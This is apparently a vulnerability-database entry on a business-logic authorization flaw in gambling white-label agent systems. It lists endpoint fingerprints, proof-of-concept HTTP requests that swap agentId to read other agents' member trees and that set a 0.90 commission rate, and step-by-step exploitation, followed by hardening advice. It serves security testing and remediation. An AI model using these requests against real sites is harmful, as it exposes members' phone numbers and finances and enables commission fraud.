---
title: Agent Hierarchy BOLA (Read All Subordinates Site-Wide / Modify Commission Rate)
cve: None (business logic)
severity: critical
cvss: 8.8
product: Gambling white-label / agent distribution system
versions: Any
ports: 80, 443
keywords: agent, agentId, hierarchy BOLA, commission, rebate, member list
entry: Change agentId to read others' subordinates, change rate to raise commission
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
/api/agent/member/list?agentId=10001     /api/agent/sub/list?agentId=
/api/report/agent/team?agentId=&date=    /api/agent/commission/set
/api/agent/rebate/config                 /api/agent/invite/bind
```

These sites pass the "master agent → agent → member" hierarchy in **request parameters**; the server only checks "is logged in", not "does this tree belong to you".

## Prerequisites

- An ordinary member account suffices (most white-label sites allow self-service agent registration, extremely low barrier).
- Capture your own `agentId` and token.

## PoC

```http
GET /api/agent/member/list?agentId=1&pageNo=1&pageSize=50 HTTP/1.1
Host: target
Authorization: Bearer <your own token>

POST /api/agent/commission/set HTTP/1.1
Content-Type: application/json

{"agentId":10001,"gameType":"lottery","rate":"0.90"}
```

## Exploitation Steps

1. Request your own `agentId` with your own token, confirm it returns your own subordinates (baseline).
2. Swap `agentId` to `1`, `10001`, `10002` (master agents are often 1 or 10000+), and see if it returns someone else's entire agent tree.
3. On a hit you get: subordinate members' phone numbers, turnover, deposits/withdrawals, rebate records — both privacy and financial exposure.
4. Raise commission: read the current rate → modify with your own account (only your own, observe whether it takes effect); being able to modify others' is higher severity.
5. Evidence: one request per agentId + comparison of returned counts; take only 1-2 records, don't export the whole table.

## Fix and Mitigation (Hardening)

- Take `agentId` from the server-side session, do not accept it from the request; enforce an "ancestor chain contains current user" condition on queries.
- Commission/rebate rate changes go through an approval workflow + dual review + audit logging; hard-code the rate cap.
- List endpoints filter by hierarchy and perform row-level authorization (return 403 rather than an empty list).

## References

- OWASP API Security Top 10: API1 BOLA / API5 BFLA.
